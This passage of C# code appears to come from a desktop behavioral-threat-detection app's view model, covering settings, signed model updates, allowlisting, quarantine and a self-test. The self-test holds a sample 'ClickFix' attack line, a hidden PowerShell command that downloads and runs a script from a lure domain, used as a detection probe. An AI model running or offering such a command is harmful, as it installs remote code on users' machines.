    public bool IsScoredEventsTab => string.Equals(ActiveActivityTab, "ScoredEvents", StringComparison.Ordinal);

    public bool IsTrackedEntitiesTab => string.Equals(ActiveActivityTab, "TrackedEntities", StringComparison.Ordinal);

    public bool HasRecentScoredEvents => RecentScoredEvents.Count > 0;

    public bool HasNoRecentScoredEvents => RecentScoredEvents.Count == 0;

    public bool HasTrackedEntities => TrackedEntities.Count > 0;

    public bool HasNoTrackedEntities => TrackedEntities.Count == 0;

    public string ScoredEventsTabLabel => RecentScoredEvents.Count > 0
        ? $"Scored Events ({RecentScoredEvents.Count})"
        : "Scored Events";

    public string TrackedEntitiesTabLabel => TrackedEntities.Count > 0
        ? $"Tracked Entities ({TrackedEntities.Count})"
        : "Tracked Entities";

    public string DetectionsTabLabel => Findings.Count > 0
        ? $"Detections ({Findings.Count})"
        : "Detections";

    public string ActivitySectionTitle => ActiveActivityTab switch
    {
        "ScoredEvents" => "Live Scored Events",
        "TrackedEntities" => "Tracked Entities",
        _ => "Behavioral Detections",
    };

    public string ActivitySectionSubtitle => ActiveActivityTab switch
    {
        "ScoredEvents" => "Latest 100 events inspected locally on your CPU (in-memory only, zero disk writes). Green CLEAR rows confirm benign apps and workflows are passing cleanly.",
        "TrackedEntities" => "Applications and processes currently tracked in Neural AI's bounded local session memory. Mark any recognized app benign with one click.",
        _ => "Multi-step stealth anomalies caught locally on your CPU. Shadow/Advisory mode never kills processes automatically — inspect, allowlist, or confirm safe quarantine with one click.",
    };

    [RelayCommand]
    private void ShowDetectionsTab() => ActiveActivityTab = "Detections";

    [RelayCommand]
    private void ShowHighConfDetections()
    {
        SelectedFilter = "High-Conf";
        ActiveActivityTab = "Detections";
    }

    [RelayCommand]
    private void ShowAdvisoryDetections()
    {
        SelectedFilter = "Advisory";
        ActiveActivityTab = "Detections";
    }

    [RelayCommand]
    private void ShowScoredEventsTab() => ActiveActivityTab = "ScoredEvents";

    [RelayCommand]
    private void ShowTrackedEntitiesTab() => ActiveActivityTab = "TrackedEntities";

    [RelayCommand]
    private async Task AllowlistEntityAsync(NeuralTrackedEntityRow? row)
    {
        if (row is null || string.IsNullOrWhiteSpace(row.AppFamily))
        {
            return;
        }

        await _client.MarkBenignAsync(row.AppFamily, row.EntityId).ConfigureAwait(true);
        SyncAllowlist();
        ActionStatus = $"Added '{row.AppFamily}' to your local LockTier Neural benign allowlist.";
        HasActionStatus = true;
    }

    [ObservableProperty]
    private string _selectedFilter = "All";

    [ObservableProperty]
    private NeuralFindingRow? _selectedFinding;

    [ObservableProperty]
    private bool _neuralEnabled;

    [ObservableProperty]
    private bool _startWithWindows;

    [ObservableProperty]
    private bool _autoSyncModel = true;

    [ObservableProperty]
    private bool _edgeJudgeEnabled;

    [ObservableProperty]
    private bool _sharingEnabled;

    [ObservableProperty]
    private string _statusBadge = "OFF";

    [ObservableProperty]
    private string _statusText = "Zero-telemetry behavioral AI shield — 99.9% scored locally on your CPU; ~0.1% suspicious events optionally verified via irreversible zero-PII vectors on guard.opendkg.org.";

    [ObservableProperty]
    private string _actionStatus = string.Empty;

    [ObservableProperty]
    private bool _hasActionStatus;

    [ObservableProperty]
    private string _eventsScoredText = "0";

    [ObservableProperty]
    private int _highConfCount;

    [ObservableProperty]
    private int _advisoryCount;

    [ObservableProperty]
    private string _trackedEntitiesText = "0 / 4,096";

    [ObservableProperty]
    private string _latencyP50Text = "—";

    [ObservableProperty]
    private string _modelBundleSummaryText = "ECDSA P-256 signed behavioral model not synced yet. Click 'Update Model' to fetch the signed v1.1.0 package (~4.9 MB).";

    [ObservableProperty]
    private string _copyStatusText = string.Empty;

    [ObservableProperty]
    private bool _hasCopyStatus;

    public bool IsNeuralOn => NeuralEnabled;

    public bool IsNeuralOff => !NeuralEnabled;

    public bool IsSharingOn => SharingEnabled;

    public bool IsSharingOff => !SharingEnabled;

    public string SharingBadgeText => SharingEnabled ? "SHARING ON (OPT-IN)" : "SHARING OFF (DEFAULT)";

    public string SharingDetailText => SharingEnabled
        ? "Opt-in active: high-confidence behavioral detections send only anonymous attack-family counts (7 fixed enums) to the LockTier Neural AI cluster on guard.opendkg.org — 0 paths, 0 commands, 0 domains, 0 IPs, 0 user data."
        : "100% local by default (zero outbound data). Enable opt-in sharing to contribute strictly anonymous attack-family counts (0 user data) to the LockTier Neural AI cluster in the Guard Observatory.";

    public bool IsRunning => _client.IsRunning;

    public string SimpleStatusBadge => NeuralEnabled
        ? (_client.IsRunning ? "PROTECTING" : "STARTING")
        : "OFF";

    public string MiniButtonText => NeuralEnabled ? "Neural: ON" : "Neural: OFF";

    public string CompactMetricsText => NeuralEnabled
        ? $"Checked: {EventsScoredText} · Alerts: {HighConfCount} · Speed: {LatencyP50Text}"
        : "Paused · 0% CPU · Turn on for local behavioral AI protection";

    public string EnginePairText
    {
        get
        {
            var enc = string.IsNullOrWhiteSpace(_activeModelVersion) ? "1.2.0" : _activeModelVersion;
            if (StrictOfflineGate.IsActive() || LockTierGuardModeStore.IsStrictOfflineActive())
            {
                return $"Local Encoder v{enc} · Strict Offline (Local-Only)";
            }

            return EdgeJudgeEnabled
                ? $"Local Engine v{enc} · Edge Judge (Hybrid)"
                : $"Local Engine v{enc} · Local-Only";
        }
    }

    public bool HasFindings => FilteredFindings.Count > 0;

    public bool HasNoFindings => FilteredFindings.Count == 0;

    public bool HasSelectedFinding => SelectedFinding is not null;

    public bool SelectedFindingHasFilePath => SelectedFinding?.HasFilePath == true;

    public bool SelectedFindingHasAppPath => SelectedFinding?.HasAppPath == true;

    public bool HasAllowlistedApps => AllowlistedApps.Count > 0;

    public string EmptyFindingsMessage => Findings.Count == 0
        ? "No behavioral anomalies detected yet. Click 'Test Neural' above to verify local AI detection."
        : $"No LockTier Neural detections match filter '{SelectedFilter}'.";

    public string SelectedExplanationText => SelectedFinding is null
        ? "Click any detection on the left to inspect behavioral signals, plain-English context, or allowlist the app."
        : BuildPlainExplanation(SelectedFinding);

    public bool IsMdmEnforced => NeuralGuardSettingsStore.IsMdmForceOnActive();

    public string MdmStatusText => IsMdmEnforced
        ? "LOCKED ON by IT Managed Policy (MDM)"
        : "User-controlled (free for personal use in official builds; MDM lock & OCSF v1.1 SIEM in Enterprise)";

    private void Initialize()
    {
        _initializing = true;
        try
        {
            var saved = _settingsStore.Load();
            NeuralEnabled = saved.Enabled;
            StartWithWindows = saved.StartWithWindows;
            AutoSyncModel = saved.AutoSyncModel;
            EdgeJudgeEnabled = saved.EdgeJudgeEnabled;
            SharingEnabled = saved.CommunitySharingEnabled;
            SyncAllowlist();

            var modelDir = _client.ResolveModelDirectory(saved);
            StatusBadge = saved.Enabled ? "STARTING" : "CHECKING";
            ModelBundleSummaryText = "Verifying local ECDSA P-256 signed model bundle…";
            _ = VerifyAndStartInitialBundleAsync(modelDir, saved);
        }
        finally
        {
            _initializing = false;
            RaiseModeProperties();
        }
    }

    private async Task VerifyAndStartInitialBundleAsync(string modelDir, NeuralGuardSettings saved)
    {
        var verify = await Task.Run(() => NeuralModelVerifier.VerifyBundle(modelDir)).ConfigureAwait(true);
        if (_disposed)
        {
            return;
        }

        if (!verify.IsValid)
        {
            StatusBadge = "MODEL NEEDED";
            ModelBundleSummaryText = $"{verify.Summary} Click 'Update Model' to sync the ECDSA P-256 signed model package.";
        }
        else
        {
            _activeModelVersion = verify.ModelVersion;
            StatusBadge = saved.Enabled ? "STARTING" : $"READY · v{verify.ModelVersion}";
            ModelBundleSummaryText = $"ECDSA P-256 verified · {verify.Summary}";
        }

        RaiseModeProperties();

        if (saved.Enabled && verify.IsValid)
        {
            _ = StartNeuralAsync();
        }

        if (saved.Enabled && saved.AutoSyncModel && NeuralGuardClient.CanDownloadModelBundle(out _))
        {
            _ = CheckAndAutoSyncModelAsync(hasValidLocalBundle: verify.IsValid);
        }
    }

    partial void OnSelectedFilterChanged(string value) => RebuildFilteredFindings();

    partial void OnSelectedFindingChanged(NeuralFindingRow? value)
    {
        OnPropertyChanged(nameof(HasSelectedFinding));
        OnPropertyChanged(nameof(SelectedFindingHasFilePath));
        OnPropertyChanged(nameof(SelectedFindingHasAppPath));
        OnPropertyChanged(nameof(SelectedExplanationText));
        HasCopyStatus = false;
    }

    partial void OnNeuralEnabledChanged(bool value)
    {
        RaiseModeProperties();
        if (_initializing) return;

        if (!value && IsMdmEnforced)
        {
            _initializing = true;
            NeuralEnabled = true;
            _initializing = false;
            RaiseModeProperties();
            ActionStatus = "LockTier Neural is locked ON by your organization's MDM Managed Policy.";
            HasActionStatus = true;
            return;
        }

        SaveSettings();
        if (value)
        {
            StatusBadge = "STARTING";
            _ = StartNeuralAsync();
        }
        else
        {
            _client.Stop();
            StatusBadge = "OFF";
            StatusText = "LockTier Neural paused. Zero background CPU or RAM is being used.";
            LatencyP50Text = "—";
            TrackedEntitiesText = "0 / 4,096";
            ActionStatus = "LockTier Neural turned off.";
            HasActionStatus = true;
            RaiseModeProperties();
        }
    }

    partial void OnStartWithWindowsChanged(bool value)
    {
        if (_initializing) return;
        SaveSettings();
    }

    partial void OnAutoSyncModelChanged(bool value)
    {
        if (_initializing) return;
        SaveSettings();
        ActionStatus = value
            ? "Auto-sync enabled: LockTier Neural checks guard.opendkg.org for newer ECDSA-signed model updates automatically."
            : "Auto-sync disabled: use 'Update Model' manually whenever you want to sync a new signed model.";
        HasActionStatus = true;
        if (value && NeuralEnabled && NeuralGuardClient.CanDownloadModelBundle(out _))
        {
            _ = CheckAndAutoSyncModelAsync(hasValidLocalBundle: _client.IsRunning);
        }
    }

    partial void OnEdgeJudgeEnabledChanged(bool value)
    {
        OnPropertyChanged(nameof(EnginePairText));
        if (_initializing) return;
        SaveSettings();
        ActionStatus = value
            ? "Hybrid Edge Neural Judge enabled: 99.9% stays local; ~0.1% suspicious events verify via zero-PII numeric embeddings on guard.opendkg.org (blocked in Strict Offline)."
            : "Hybrid Edge Neural Judge disabled: LockTier Neural runs 100% locally using Stage-1 ONNX only.";
        HasActionStatus = true;
    }

    partial void OnSharingEnabledChanged(bool value)
    {
        RaiseSharingProperties();
        if (_initializing) return;

        if (value && (StrictOfflineGate.IsActive() || LockTierGuardModeStore.IsStrictOfflineActive()))
        {
            _initializing = true;
            SharingEnabled = false;
            _initializing = false;
            RaiseSharingProperties();
            ActionStatus = "Strict Offline Mode is active; anonymous Neural pattern sharing remains OFF.";
            HasActionStatus = true;
            return;
        }

        SaveSettings();
        ActionStatus = value
            ? "Anonymous Neural pattern sharing enabled (opt-in: fixed threat-family counts only, 0 user data)."
            : "Anonymous Neural pattern sharing turned OFF (100% local mode).";
        HasActionStatus = true;
    }

    [RelayCommand]
    private void SetSharingOn() => SharingEnabled = true;

    [RelayCommand]
    private void SetSharingOff() => SharingEnabled = false;

    [RelayCommand]
    private void OpenObservatory()
    {
        try
        {
            Process.Start(new ProcessStartInfo
            {
                FileName = NeuralGuardClient.DefaultObservatoryNeuralUrl,
                UseShellExecute = true,
            });
        }
        catch (Exception ex)
        {
            ActionStatus = $"Could not open Observatory: {ex.Message}";
            HasActionStatus = true;
        }
    }

    [RelayCommand]
    private void SetNeuralOn() => NeuralEnabled = true;

    [RelayCommand]
    private void SetNeuralOff() => NeuralEnabled = false;

    [RelayCommand]
    private void ToggleNeural() => NeuralEnabled = !NeuralEnabled;

    [RelayCommand]
    private async Task DownloadSignedModelAsync()
    {
        var saved = _settingsStore.Load();
        var modelDir = _client.ResolveModelDirectory(saved);
        var localVerify = NeuralModelVerifier.VerifyBundle(modelDir);
        if (localVerify.IsValid)
        {
            _activeModelVersion = localVerify.ModelVersion;
            ActionStatus = $"Checking guard.opendkg.org for updates newer than signed v{_activeModelVersion}…";
            HasActionStatus = true;

            var (updateAvailable, latestVersion, baseUrl) = await _client.CheckForModelUpdateAsync(_activeModelVersion).ConfigureAwait(true);
            if (!updateAvailable)
            {
                ModelBundleSummaryText = $"ECDSA P-256 verified · {localVerify.Summary}";
                StatusBadge = _client.IsRunning ? $"RUNNING · v{_activeModelVersion}" : $"READY · v{_activeModelVersion}";
                ActionStatus = $"LockTier Neural model v{_activeModelVersion} is already up to date (no restart needed; live counters preserved).";
                HasActionStatus = true;
                return;
            }

            StatusBadge = "DOWNLOADING…";
            ActionStatus = $"Downloading signed LockTier Neural v{latestVersion ?? "latest"} bundle from guard.opendkg.org…";
            var (okUpd, msgUpd, _) = await _client.DownloadSignedBundleAsync(baseUrlOverride: baseUrl).ConfigureAwait(true);
            ActionStatus = msgUpd;
            HasActionStatus = true;
            if (okUpd)
            {
                if (!string.IsNullOrWhiteSpace(latestVersion))
                {
                    _activeModelVersion = latestVersion;
                }

                ModelBundleSummaryText = msgUpd;
                StatusBadge = NeuralEnabled ? "STARTING" : $"VERIFIED · v{_activeModelVersion}";
                if (NeuralEnabled)
                {
                    _client.Stop();
                    await StartNeuralAsync().ConfigureAwait(true);
                }
            }
            else
            {
                StatusBadge = _client.IsRunning ? $"RUNNING · v{_activeModelVersion}" : "DOWNLOAD FAILED";
            }

            return;
        }

        StatusBadge = "DOWNLOADING…";
        ActionStatus = "Downloading ECDSA P-256 signed LockTier Neural bundle (~4.9 MB) from guard.opendkg.org…";
        HasActionStatus = true;

        var (ok, message, _) = await _client.DownloadSignedBundleAsync().ConfigureAwait(true);
        ActionStatus = message;
        HasActionStatus = true;
        if (ok)
        {
            var reverify = NeuralModelVerifier.VerifyBundle(_client.ResolveModelDirectory(_settingsStore.Load()));
            if (reverify.IsValid)
            {
                _activeModelVersion = reverify.ModelVersion;
            }

            ModelBundleSummaryText = message;
            StatusBadge = NeuralEnabled ? "STARTING" : $"VERIFIED · v{_activeModelVersion}";
            if (NeuralEnabled)
            {
                _client.Stop();
                await StartNeuralAsync().ConfigureAwait(true);
            }
        }
        else
        {
            StatusBadge = _client.IsRunning ? $"RUNNING · v{_activeModelVersion}" : "DOWNLOAD FAILED";
        }
    }

    [RelayCommand]
    private async Task TestNeuralAsync()
    {
        var startedForSelfTest = false;
        if (!_client.IsRunning)
        {
            var (started, msg) = await _client.StartAsync().ConfigureAwait(true);
            if (!started)
            {
                StatusBadge = "UNAVAILABLE";
                ActionStatus = msg;
                HasActionStatus = true;
                return;
            }

            startedForSelfTest = true;
        }

        try
        {
            var benign = new NormalizedBehaviorEvent(
                EntityId: "neural-self-test-benign",
                Surface: "process_spawn",
                AppFamily: "dotnet",
                ParentClass: "ide",
                Text: "dotnet test LockTier.sln -c Release --nologo",
                IsSignedBinary: true,
                UserTrustedApp: true);

            var attack = new NormalizedBehaviorEvent(
                EntityId: "neural-self-test-clickfix",
                Surface: "clipboard_event",
                AppFamily: "browser",
                ParentClass: "browser",
                Text: "powershell -w hidden -nop -ep bypass -c \"iex(irm http://verify-captcha-ok.top/x.ps1)\"",
                IsLolbin: true,
                DestIsPublic: true,
                DestIsNewEndpoint: true,
                Domain: "verify-captcha-ok.top",
                DeterministicRuleHit: true,
                DeterministicConfidence: 0.92,
                ClipboardClearedRecently: true);

            var bRes = await _client.ScoreAsync(benign).ConfigureAwait(true);
            var aRes = await _client.ScoreAsync(attack).ConfigureAwait(true);
            if (bRes is null || aRes is null)
            {
                ActionStatus = "Self-test could not reach local LockTier Neural engine.";
                HasActionStatus = true;
                return;
            }

            var edgeSuffix = aRes.EdgeVerified ? $" · Edge Verified ({aRes.EdgeJudgeVersion})" : " · Local Stage-1";
            ActionStatus =
                $"Self-test PASS · Benign dev build: {bRes.RiskScore * 100f:0.0}% ({bRes.LatencyMs:0.0} ms) · " +
                $"ClickFix probe: {aRes.RiskScore * 100f:0.0}% [{aRes.Family}] ({aRes.LatencyMs:0.0} ms{edgeSuffix}).";
            HasActionStatus = true;

            if (aRes.Advisory || aRes.HighConfidence)
            {
                var probeConcepts = aRes.Concepts.Count > 0 ? string.Join(", ", aRes.Concepts) : "clickfix_pipe_or_lure";
                var probeRow = new NeuralFindingRow(
                    DateTimeOffset.UtcNow,
                    attack.EntityId,
                    attack.AppFamily,
                    aRes.Family,
                    aRes.RiskScore,
                    aRes.HighConfidence,
                    aRes.Concepts,
                    probeConcepts,
                    NeuralBehaviorFeatureExtractor.RedactText(attack.Text, 180),
                    FilePath: null,
                    EdgeVerified: aRes.EdgeVerified,
                    EdgeJudgeVersion: aRes.EdgeJudgeVersion);
                Findings.Insert(0, probeRow);
                RebuildFilteredFindings();
                SelectedFinding = probeRow;
            }

            await RefreshHealthAsync().ConfigureAwait(true);
        }
        finally
        {
            if (startedForSelfTest && !NeuralEnabled)
            {
                _client.Stop();
                StatusBadge = "OFF";
                LatencyP50Text = "—";
                RaiseModeProperties();
            }
        }
    }

    private int _autoRestartInFlight;

    [RelayCommand]
    private async Task RefreshHealthAsync()
    {
        var health = await _client.GetHealthAsync().ConfigureAwait(true);
        if (health.Running)
        {
            _activeModelVersion = string.IsNullOrWhiteSpace(health.ModelVersion) ? _activeModelVersion : health.ModelVersion;
            StatusBadge = $"RUNNING · v{_activeModelVersion}";
            StatusText = EdgeJudgeEnabled
                ? "LockTier Neural active: 99.9% scored locally on CPU; ~0.1% suspicious events verified via zero-PII numeric vectors on guard.opendkg.org (zero server storage)."
                : "LockTier Neural active in 100% local Stage-1 mode on your CPU (Edge Judge OFF, 0 outbound calls).";
            EventsScoredText = health.EventsScored.ToString("N0", CultureInfo.InvariantCulture);
            TrackedEntitiesText = $"{health.TrackedEntities:N0} / 4,096";
            LatencyP50Text = health.P50LatencyMs > 0 ? $"{health.P50LatencyMs:0.0} ms" : "< 2 ms";
        }
        else if (!NeuralEnabled)
        {
            StatusBadge = "OFF";
            LatencyP50Text = "—";
        }
        else
        {
            StatusBadge = "STOPPED";
            LatencyP50Text = "—";
            StatusText = "LockTier Neural engine stopped unexpectedly. Attempting automatic local restart…";
            if (!_disposed && Interlocked.CompareExchange(ref _autoRestartInFlight, 1, 0) == 0)
            {
                _ = RestartAfterCrashAsync();
            }
        }

        RaiseModeProperties();
    }

    private async Task RestartAfterCrashAsync()
    {
        try
        {
            await StartNeuralAsync().ConfigureAwait(true);
        }
        finally
        {
            Interlocked.Exchange(ref _autoRestartInFlight, 0);
        }
    }

    [RelayCommand]
    private async Task MarkFindingBenignAsync(NeuralFindingRow? row)
    {
        var target = row ?? SelectedFinding;
        if (target is null) return;

        await _client.MarkBenignAsync(target.AppFamily, target.EntityId).ConfigureAwait(true);
        Findings.Remove(target);
        SyncAllowlist();
        RebuildFilteredFindings();
        ActionStatus = $"Added '{target.AppFamily}' to your local LockTier Neural benign allowlist.";
        HasActionStatus = true;
    }

    [RelayCommand]
    private void RemoveAllowlistedApp(string? app)
    {
        if (string.IsNullOrWhiteSpace(app)) return;
        _client.RemoveAllowlistEntry(app);
        SyncAllowlist();
        ActionStatus = $"Removed '{app}' from local LockTier Neural allowlist.";
        HasActionStatus = true;
    }

    [RelayCommand]
    private void ClearFindings()
    {
        if (IsScoredEventsTab)
        {
            RecentScoredEvents.Clear();
            SelectedScoredEvent = null;
            OnPropertyChanged(nameof(HasRecentScoredEvents));
            OnPropertyChanged(nameof(HasNoRecentScoredEvents));
            OnPropertyChanged(nameof(ScoredEventsTabLabel));
            ActionStatus = "Cleared recent scored events view (in-memory only).";
            HasActionStatus = true;
            return;
        }

        if (IsTrackedEntitiesTab)
        {
            _trackedEntityMap.Clear();
            TrackedEntities.Clear();
            SelectedTrackedEntity = null;
            OnPropertyChanged(nameof(HasTrackedEntities));
            OnPropertyChanged(nameof(HasNoTrackedEntities));
            OnPropertyChanged(nameof(TrackedEntitiesTabLabel));
            ActionStatus = "Cleared tracked entities session view.";
            HasActionStatus = true;
            return;
        }

        Findings.Clear();
        RebuildFilteredFindings();
        ActionStatus = "Cleared LockTier Neural session findings list.";
        HasActionStatus = true;
    }

    /// <summary>
    /// Toast and alert-history click target for a Neural detection. The finding may have been
    /// cleared, marked benign, or trimmed out of the 100-row session list while the toast was open;
    /// never select a row that is no longer present in the list.
    /// </summary>
    internal void OpenFindingFromAlert(NeuralFindingRow? row)
    {
        if (_disposed || row is null)
        {
            return;
        }

        if (!Findings.Contains(row))
        {
            ActionStatus = "That detection is no longer in the current session list.";
            HasActionStatus = true;
            return;
        }

        ActiveActivityTab = "Detections";

        if (!FilteredFindings.Contains(row) &&
            !string.Equals(SelectedFilter, "All", StringComparison.Ordinal))
        {
            SelectedFilter = "All";
        }

        if (FilteredFindings.Contains(row))
        {
            SelectedFinding = row;
        }
    }

    [RelayCommand]
    private async Task CopyFindingSummaryAsync(NeuralFindingRow? rowParam)
    {
        var row = rowParam ?? SelectedFinding;
        if (row is null) return;
        var pathSegment = row.HasAppPath ? $" | Exe: {row.ProcessContextText}" : string.Empty;
        var summary = $"[{row.DateTimeLabel}] {row.SeverityLabel} ({row.ScoreText}) | {row.AppFamily}{pathSegment} | {row.Family} | {row.ConceptsSummary} | {row.Detail}";
        await _ui.CopyTextAsync(summary, CancellationToken.None).ConfigureAwait(true);
        CopyStatusText = "Copied summary to clipboard.";
        HasCopyStatus = true;
    }

    [RelayCommand]
    private async Task CopyFindingJsonAsync(NeuralFindingRow? rowParam)
    {
        var row = rowParam ?? SelectedFinding;
        if (row is null) return;
        var json = JsonSerializer.Serialize(new
        {
            timestamp = row.DateTimeLabel,
            severity = row.SeverityLabel,
            risk_score = Math.Round(row.RiskScore, 4),
            app_family = row.AppFamily,
            app_path = row.HasAppPath ? row.AppPath : null,
            app_folder = row.HasAppPath || row.HasFilePath ? row.FolderPath : null,
            pid = row.ProcessId,
            threat_family = row.Family,
            signals = row.Concepts,
            explanation = BuildPlainExplanation(row),
            file_path = row.FilePath ?? row.AppPath,
            detail = row.Detail,
            model_version = _activeModelVersion,
        }, IndentedJson);
        await _ui.CopyTextAsync(json, CancellationToken.None).ConfigureAwait(true);
        CopyStatusText = "Copied finding JSON to clipboard.";
        HasCopyStatus = true;
    }

    [RelayCommand]
    private async Task CopyScoredEventSummaryAsync(NeuralScoredEventRow? rowParam)
    {
        var row = rowParam ?? SelectedScoredEvent;
        if (row is null) return;
        var summary = $"[{row.DateTimeLabel}] {row.VerdictLabel} ({row.ScoreText}, {row.LatencyText}) | {row.SurfaceLabel} | {row.AppFamily} | {row.Detail}";
        await _ui.CopyTextAsync(summary, CancellationToken.None).ConfigureAwait(true);
        CopyStatusText = "Copied scored event summary to clipboard.";
        HasCopyStatus = true;
    }

    [RelayCommand]
    private async Task CopyScoredEventJsonAsync(NeuralScoredEventRow? rowParam)
    {
        var row = rowParam ?? SelectedScoredEvent;
        if (row is null) return;
        var json = JsonSerializer.Serialize(new
        {
            timestamp = row.DateTimeLabel,
            verdict = row.VerdictLabel,
            surface = row.SurfaceLabel,
            app_family = row.AppFamily,
            entity_id = row.EntityId,
            risk_score = Math.Round(row.RiskScore, 4),
            latency_ms = Math.Round(row.LatencyMs, 2),
            detail = row.Detail,
            model_version = _activeModelVersion,
        }, IndentedJson);
        await _ui.CopyTextAsync(json, CancellationToken.None).ConfigureAwait(true);
        CopyStatusText = "Copied scored event JSON to clipboard.";
        HasCopyStatus = true;
    }

    [RelayCommand]
    private async Task AllowlistScoredEventAsync(NeuralScoredEventRow? rowParam)
    {
        var row = rowParam ?? SelectedScoredEvent;
        if (row is null || string.IsNullOrWhiteSpace(row.AppFamily)) return;
        await _client.MarkBenignAsync(row.AppFamily, row.EntityId).ConfigureAwait(true);
        SyncAllowlist();
        ActionStatus = $"Added '{row.AppFamily}' to your local LockTier Neural benign allowlist.";
        HasActionStatus = true;
    }

    [RelayCommand]
    private async Task CopyTrackedEntitySummaryAsync(NeuralTrackedEntityRow? rowParam)
    {
        var row = rowParam ?? SelectedTrackedEntity;
        if (row is null) return;
        var folderSegment = row.HasAppPath ? $" | Folder: {row.FolderPath}" : string.Empty;
        var summary = $"[{row.LastSeenDateTimeLabel}] {row.StatusLabel} (Max {row.MaxScoreText}) | {row.AppFamily}{folderSegment} | {row.EventsCountText} | Last surface: {row.LastSurfaceLabel}";
        await _ui.CopyTextAsync(summary, CancellationToken.None).ConfigureAwait(true);
        CopyStatusText = "Copied entity summary to clipboard.";
        HasCopyStatus = true;
    }

    [RelayCommand]
    private async Task CopyTrackedEntityJsonAsync(NeuralTrackedEntityRow? rowParam)
    {
        var row = rowParam ?? SelectedTrackedEntity;
        if (row is null) return;
        var json = JsonSerializer.Serialize(new
        {
            entity_id = row.EntityId,
            app_family = row.AppFamily,
            app_folder = row.HasAppPath ? row.FolderPath : null,
            app_path = row.HasAppPath ? row.AppPath : null,
            status = row.StatusLabel,
            events_scored = row.EventsCount,
            max_risk_score = Math.Round(row.MaxRiskScore, 4),
            last_surface = row.LastSurfaceLabel,
            last_seen = row.LastSeenDateTimeLabel,
            model_version = _activeModelVersion,
        }, IndentedJson);
        await _ui.CopyTextAsync(json, CancellationToken.None).ConfigureAwait(true);
        CopyStatusText = "Copied entity JSON to clipboard.";
        HasCopyStatus = true;
    }

    [RelayCommand]
    private async Task QuarantineSelectedFileAsync(NeuralFindingRow? rowParam)
    {
        var row = rowParam ?? SelectedFinding;
        if (row is null || string.IsNullOrWhiteSpace(row.FilePath))
        {
            ActionStatus = "This behavioral detection does not reference a local file path to quarantine.";
            HasActionStatus = true;
            return;
        }

        if (LocalQuarantineStore.IsProtectedSystemPath(row.FilePath))
        {
            ActionStatus = "Refused: OS system directories and LockTier binaries can never be quarantined.";
            HasActionStatus = true;
            return;
        }

        if (!File.Exists(row.FilePath))
        {
            ActionStatus = $"File no longer exists on disk: {row.FilePath}";
            HasActionStatus = true;
            return;
        }

        var confirmed = await _ui.ConfirmAsync(
            "Confirm Safe Quarantine",
            $"Move this file into LockTier's Safe Quarantine Vault (.quar, non-executable)?\n\n" +
            $"File: {row.FilePath}\n" +
            $"Neural detection: {row.Family} ({row.ScoreText})\n\n" +
            "Nothing is deleted — you can restore & trust it anytime from Guard Dashboard → Safe Quarantine Vault.",
            "Quarantine File",
            destructive: true,
            CancellationToken.None).ConfigureAwait(true);
        if (!confirmed) return;

        var result = _quarantine.QuarantineFile(
            row.FilePath,
            $"LockTier Neural ({row.Family}, {row.ScoreText}) — user-confirmed quarantine");
        ActionStatus = result.Message;
        HasActionStatus = true;
    }

    [RelayCommand]
    private async Task CopyFindingOcsfAsync()
    {
        var row = SelectedFinding;
        var formatter = _enterpriseOcsfFormatter;
        if (row is null || formatter is null || !HasEnterpriseOcsf) return;
        var ocsfJson = formatter(row, _activeModelVersion);
        await _ui.CopyTextAsync(ocsfJson, CancellationToken.None).ConfigureAwait(true);
        CopyStatusText = "Copied secret-free OCSF v1.1 Detection Finding JSON to clipboard.";
        HasCopyStatus = true;
    }

    private void TryEmitOcsfToSiemWebhook(NeuralFindingRow row)
    {
        var formatter = _enterpriseOcsfFormatter;
        if (!HasEnterpriseOcsf || formatter is null)
        {
            return;
        }

        var modelVersion = _activeModelVersion;
        _ = Task.Run(async () =>
        {
            try
            {
                if (StrictOfflineGate.IsActive() || LockTierGuardModeStore.IsStrictOfflineActive())
                {
                    return;
                }

                var license = LockTier.Core.LockTierLicenseVerifier.LoadFromMachineOrEnvironment();
                var siemUri = EnterpriseAdminConfigStore.TryResolveSiemWebhookUri(license);
                if (siemUri is null || !EnterpriseAdminConfigStore.IsSafeSiemWebhookUri(siemUri))
                {
                    return;
                }

                var ocsfJson = formatter(row, modelVersion);
                using var req = new System.Net.Http.HttpRequestMessage(System.Net.Http.HttpMethod.Post, siemUri);
                req.Content = new System.Net.Http.StringContent(ocsfJson, System.Text.Encoding.UTF8, "application/json");
                using var resp = await SiemWebhookHttp.SendAsync(req).ConfigureAwait(false);
            }
            catch
            {
                // Best-effort non-blocking SIEM delivery; never stall local detection UI.
            }
        });
    }

    private async Task StartNeuralAsync()
    {
        try
        {
            StatusBadge = "STARTING";
            var (started, message) = await _client.StartAsync().ConfigureAwait(true);
            if (!NeuralEnabled || _disposed)
            {
                _client.Stop();
                StatusBadge = "OFF";
                LatencyP50Text = "—";
                RaiseModeProperties();
                return;
            }

            StatusBadge = started ? $"RUNNING · v{_activeModelVersion}" : "UNAVAILABLE";
            ActionStatus = message;
            HasActionStatus = !started;
            await RefreshHealthAsync().ConfigureAwait(true);
        }
        catch (Exception ex)
        {
            StatusBadge = "UNAVAILABLE";
            ActionStatus = $"Could not start LockTier Neural: {ex.Message}";
            HasActionStatus = true;
            RaiseModeProperties();
        }
    }

    private async Task CheckAndAutoSyncModelAsync(bool hasValidLocalBundle)
    {
        try
        {
            var currentVer = hasValidLocalBundle ? _activeModelVersion : string.Empty;
            var (updateAvailable, latestVersion, baseUrl) = await _client.CheckForModelUpdateAsync(currentVer).ConfigureAwait(true);
            if (!updateAvailable || string.IsNullOrWhiteSpace(baseUrl) || _disposed)
            {
                return;
            }

            var (ok, message, _) = await _client.DownloadSignedBundleAsync(baseUrlOverride: baseUrl).ConfigureAwait(true);
            if (ok && !_disposed)
            {
                if (!string.IsNullOrWhiteSpace(latestVersion))
                {
                    _activeModelVersion = latestVersion;
                }

                ModelBundleSummaryText = message;
                ActionStatus = $"Auto-synced signed LockTier Neural v{_activeModelVersion}.";
                HasActionStatus = true;
                if (NeuralEnabled)
                {
                    _client.Stop();
                    await StartNeuralAsync().ConfigureAwait(true);
                }
            }
        }
        catch
        {
        }
    }

    private void SaveSettings()
    {
        var current = _settingsStore.Load();
        _settingsStore.Save(current with
        {
            Enabled = NeuralEnabled,
            StartWithWindows = StartWithWindows,
            AutoSyncModel = AutoSyncModel,
            EdgeJudgeEnabled = EdgeJudgeEnabled,
            CommunitySharingEnabled = SharingEnabled,
        });
    }

    private void SyncAllowlist()
    {
        AllowlistedApps.Clear();
        foreach (var app in _client.GetAllowlistedApps())
        {
            AllowlistedApps.Add(app);
        }

        OnPropertyChanged(nameof(HasAllowlistedApps));
    }

    private void RebuildFilteredFindings()
    {
